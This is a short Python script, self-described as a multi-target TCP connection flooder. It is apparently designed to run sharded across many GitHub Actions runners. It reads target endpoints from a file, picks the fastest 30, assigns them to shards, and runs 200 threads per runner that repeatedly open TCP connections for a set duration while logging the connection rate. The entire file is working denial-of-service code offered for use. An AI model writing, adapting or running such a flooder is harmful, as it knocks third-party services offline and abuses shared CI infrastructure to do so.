"""Multi-target TCP connection flooder for GHA. No spoofing (Azure-safe)."""
import os, socket, sys, time, threading

SHARD = int(os.environ.get('SHARD', '0'))
SHARDS = int(os.environ.get('SHARDS', '20'))
DURATION = int(os.environ.get('DURATION', '900'))
RATE = int(os.environ.get('RATE', '2500'))
EDGES = os.environ.get('EDGES', 'edges.txt')
CONNS = 200 # Max concurrent threads per runner

def log(*a): print(*a, flush=True)

def rtt(ip, port):
    t = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=2); s.close()
        return (time.time() - t) * 1000
    except Exception: return 9999

rows = []
for line in open(EDGES):
    line = line.strip()
    if line:
        ep = line.split('	')[0]
        ip, _, port = ep.partition(':')
        try: rows.append((ip, int(port)))
        except: pass

ranked = sorted(((rtt(ip, p), ip, p) for ip, p in rows), key=lambda x: x[0])[:30]
mine = [(r[1], r[2]) for i, r in enumerate(ranked) if i % SHARDS == (SHARD % SHARDS)]
if not mine: sys.exit(0)
log("shard %d targeting: %s" % (SHARD, mine))

sent = 0
lock = threading.Lock()
def flood():
    global sent
    end = time.time() + DURATION
    while time.time() < end:
        for ip, port in mine:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                s.connect((ip, port))
                with lock: sent += 1
                s.close()
            except: pass

threads = []
for _ in range(CONNS):
    t = threading.Thread(target=flood, daemon=True)
    t.start()
    threads.append(t)

t0 = time.time()
last = 0
while time.time() < (t0 + DURATION):
    now = time.time()
    if now - last > 15:
        last = now
        with lock: log("t+%ds conns=%d rate=%.0f cps" % (now - t0, sent, sent / max(now - t0, 1)))
    time.sleep(1)

log("done total=%d" % sent)
